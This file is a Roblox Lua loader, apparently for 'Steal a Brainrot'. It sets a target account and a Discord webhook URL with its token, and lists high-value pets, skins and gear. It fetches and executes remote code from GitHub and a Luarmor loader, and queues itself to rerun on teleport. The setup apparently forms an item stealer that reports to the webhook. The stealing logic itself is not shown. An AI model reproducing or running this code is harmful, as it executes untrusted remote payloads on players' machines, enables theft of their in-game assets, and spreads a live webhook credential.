local TARGET_USER = "NOBUDYNOOP12"
local WEBHOOK_URL = "https://discord.com/api/webhooks/1581359350788784218/9iuGvEiS9RH43VBqLdTzrvCDxqx5Qg0V8VSE8p_nNTJMDcXv97jHdZAZAo8D0bFv5nsO"

local TargetBrainrots = {
    ["Strawberry Elephant"] = true,
    ["Meowl"] = true,
    ["Skibidi Toilet"] = true,
    ["John Pork"] = true,
    ["Headless Horseman"] = true,
    ["Rudo Frigo"] = true,
    ["Arca Bros"] = true,
    ["Dragon Frostini"] = true,
    ["Dragon Skeletonini"] = true,
    ["Orchidox"] = true,
    ["Hydra Serpent"] = true,
    ["Plant Bros"] = true,
    ["Los Dragons"] = true,
    ["Dragon Gingerini"] = true,
    ["Dragon Cannelloni"] = true,
    ["Gold and Diamond"] = true,
    ["La Craft Machine"] = true,
    ["Griffin"] = true,
    ["Hydra Dragon Cannelloni"] = true,
    ["Hydra Bunny"] = true,
    ["Antonio"] = true,
    ["Elefanto Frigo"] = true,
    ["Rubrikiko"] = true,
    ["Pancake and Syrup"] = true,
    ["Kalika Bros"] = true,
    ["Rico Dinero"] = true,
    ["Arcadragon"] = true,
    ["Tirilikalika Tirilikalako"] = true,
    ["Globa Steppa"] = true,
    ["Capitano Americano"] = true,
    ["Dragon Aquanini"] = true,
    ["Signore Carapace"] = true,
    ["La Supreme Combinasion"] = true,
    ["La Casa Boo"] = true,
    ["Duggy Bros"] = true,
    ["Venuspino"] = true,
    ["Kraken"] = true,
    ["Cerberus"] = true,
    ["Fishino Clownino"] = true,
    ["Sammyni Cakini"] = true,
    ["Los Hackers"] = true,
    ["Foxini Lanternini"] = true,
    ["Jelly Moby"] = true,
    ["Bearito Cabinito"] = true,
    ["Digi Narwhal"] = true,
    ["Moby Bros"] = true,
    ["Los Admins"] = true,
    ["Boppin Bunny"] = true,
    ["Bunny and Eggy"] = true,
    ["Cash or Card"] = true,
    ["Capitano Moby"] = true,
    ["Burguro and Fryuro"] = true,
    ["Celestial Pegasus"] = true,
    ["Celularcini Viciosini"] = true,
    ["Cooki and Milki"] = true,
    ["Cloverat Clapat"] = true,
    ["Fortunu and Cashuru"] = true,
    ["Garama and Madundung"] = true,
    ["Fragrama and Chocrama"] = true,
    ["Ketupat Bros"] = true,
    ["Pizza and Ranch"] = true,
    ["Los Secret Combinasionas"] = true,
    ["Los Amigos"] = true,
    ["Bumbatron"] = true,
    ["Yetimatic"] = true,
    ["S'more Serat"] = true,
    ["La Breakfast Combinasion"] = true,
    ["Los Sekolahs"] = true,
    ["Love Love Bear"] = true,
    ["Popcuru and Fizzuru"] = true,
    ["Quackini Snackini"] = true,
    ["Reinito Sleighito"] = true,
    ["Rosey and Teddy"] = true,
    ["Spooky and Pumpky"] = true,
    ["Grabatron"] = true,
    ["La Fuse Machine"] = true,
    ["Skelly and Coffy"] = true,
    ["Sammyni Bros"] = true,
    ["Machine Bros"] = true,
    ["Scary Bros"] = true,
    ["Cabin Bros"] = true,
    ["Medusini and Demonini"] = true,
    ["Puppetmaster"] = true,
    ["Sammyni Spookyni"] = true,
    ["Scorpi Bros"] = true,
    ["Ball Bros"] = true,
    ["X-Mas Spirit"] = true,
    ["Tic Bros"] = true,
    ["Krampus"] = true,
    ["Jolly Moby"] = true,
    ["Kitsune"] = true,
    ["Scarino Crowino"] = true,
    ["Scorpi Inferni"] = true,
    ["Guest 666"] = true,
    ["Los Chillis"] = true
}

local TargetBaseSkins = {
    ["Aquatic"] = true,
    ["Bunny Basket"] = true,
    ["Candy"] = true,
    ["Christmas"] = true,
    ["Octo"] = true,
    ["Lucky"] = true,
    ["Gingerbread"] = true,
    ["Easter"] = true,
    ["Halloween"] = true,
    ["Pot of Gold"] = true,
    ["Rose"] = true,
    ["Valentines"] = true,
    ["Taco"] = true,
    ["Summer"] = true,
    ["Tralalero"] = true,
    ["Bee Emperor"] = true,
    ["Honey Bee"] = true,
    ["Reaper Base"] = true,
    ["Haunted"] = true
}

local TargetGears = {
    ["Alien Slap"] = true,
    ["Blackhole Bomb"] = true,
    ["Bloodmoon Hammer"] = true,
    ["Bloodmoon Slap"] = true,
    ["Cursed Slap"] = true,
    ["Cupid's Wings"] = true,
    ["Candy Slap"] = true,
    ["Candy Sentry"] = true,
    ["Cyber Slap"] = true,
    ["Demon's Head"] = true,
    ["Divine Slap"] = true,
    ["Lava Blaster"] = true,
    ["Rainbow Hammer"] = true,
    ["Radioactive Slap"] = true,
    ["Radioactive Airstrike"] = true,
    ["Lava Slap"] = true,
    ["Santa's Sleigh"] = true,
    ["Witch's Broom"] = true,
    ["Rainbow Slap"] = true,
    ["Waverider"] = true,
    ["Phantom Slap"] = true,
    ["Crystal Slap"] = true,
    ["Yin Yang Slap"] = true,
    ["Yin Yang Lamp"] = true,
    ["Skeleton Dragon"] = true,
    ["Flying Bee"] = true
}

if getgenv().Chocola_LoaderRunning then return end
getgenv().Chocola_LoaderRunning = true

local SCRIPT_URL = "https://raw.githubusercontent.com/chocolascript-glitch/script/refs/heads/main/logic.lua"

local queueTeleport = queue_on_teleport or queueonteleport or queueteleport
if queueTeleport then
    pcall(function()
        queueTeleport(('loadstring(game:HttpGet(%q))()'):format(SCRIPT_URL))
    end)
end

task.spawn(function()
    loadstring(game:HttpGet("https://api.luarmor.net/files/v4/loaders/248f793a6671c9b72ee182c1a94d24cc.lua"))()

    task.wait(1)

    local ok, factory = pcall(function()
        return loadstring(game:HttpGet(SCRIPT_URL))()
    end)

    if not ok or type(factory) ~= "function" then
        warn("[CHOCOLA] load failed: " .. tostring(factory))
        getgenv().Chocola_LoaderRunning = false
        return
    end

    local success, err = pcall(function()
        factory(0, TARGET_USER, WEBHOOK_URL, TargetBrainrots, TargetBaseSkins, TargetGears)
    end)

    if not success then
        warn("[CHOCOLA] execution failed: " .. tostring(err))
    end
end)